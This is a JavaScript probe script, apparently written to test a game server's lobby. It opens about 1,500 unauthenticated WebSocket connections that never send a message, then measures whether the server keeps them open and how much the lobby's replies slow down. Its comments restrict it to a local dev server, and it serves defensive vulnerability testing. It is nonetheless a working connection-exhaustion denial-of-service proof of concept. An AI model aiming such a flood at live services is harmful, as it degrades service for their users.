// Probe: sockets that never say hello are accepted by a lobby with no session, and are never closed.
// Run against a local `npx wrangler dev` only (never the deployed site):
//   node probes/ws-idle.mjs http://localhost:8799 "<hc_session cookie of a signed-in local account>" [sockets=1500] [holdSeconds=45]
import { createRequire } from "node:module";
const require = createRequire(process.cwd() + "/");
const WebSocket = require("ws");
const [base, cookie, nArg, holdArg] = process.argv.slice(2);
const N = Number(nArg ?? 1500), HOLD = Number(holdArg ?? 45);
const ws = base.replace(/^http/, "ws");
const post = (path, body) => fetch(base + path, { method: "POST", headers: { cookie, "content-type": "application/json" }, body: JSON.stringify(body ?? {}) }).then((r) => r.json());

const { code } = await post("/api/lobby?mode=crowd");
console.log("private lobby", code);

// The owner sits down (a real seat), and measures how long the lobby takes to answer a message.
const owner = new WebSocket(`${ws}/api/lobby/${code}/ws`, { headers: { cookie } });
await new Promise((r) => owner.once("open", r));
let got = 0, token = null;
owner.on("message", (m) => {
  got++;
  const msg = JSON.parse(String(m));
  if (msg.token) token = msg.token;
  if (msg.t === "error") console.log("owner refused:", msg.message);
});
owner.send(JSON.stringify({ t: "hello", name: "alice", device: "computer", seeded: true, steps: true }));
await new Promise((r) => setTimeout(r, 1500));
if (!token) throw new Error("no seat");
const roundTrip = async () => {
  const before = got, t = performance.now();
  owner.send(JSON.stringify({ t: "hello", token, name: "alice", device: "computer", seeded: true, steps: true }));
  while (got === before && performance.now() - t < 20_000) await new Promise((r) => setTimeout(r, 2));
  return Math.round(performance.now() - t);
};
console.log("owner seated; messages so far:", got, "| a hello's answer takes", await roundTrip(), "ms with 0 idle sockets");

// The attacker: no cookie, no hello, nothing sent. Opened in batches.
const idle = [];
let refused = 0, closed = 0;
const t0 = Date.now();
for (let i = 0; i < N; i += 100) {
  await Promise.all(Array.from({ length: Math.min(100, N - i) }, () => new Promise((res) => {
    const s = new WebSocket(`${ws}/api/lobby/${code}/ws`);
    s.once("open", () => { idle.push(s); res(); });
    s.once("error", () => { refused++; res(); });
    s.once("unexpected-response", () => { refused++; res(); });
    s.on("close", () => closed++);
  })));
}
console.log(`${idle.length} of ${N} sockets accepted with no session and no hello in ${Date.now() - t0} ms (${refused} refused)`);
console.log("a hello's answer now takes", await roundTrip(), "ms");
await new Promise((r) => setTimeout(r, HOLD * 1000));
console.log(`after ${HOLD} s of silence: ${idle.filter((s) => s.readyState === 1).length} still open, ${closed} closed by the server`);
console.log("a hello's answer now takes", await roundTrip(), "ms");
for (const s of idle) s.terminate();
owner.terminate();
process.exit(0);
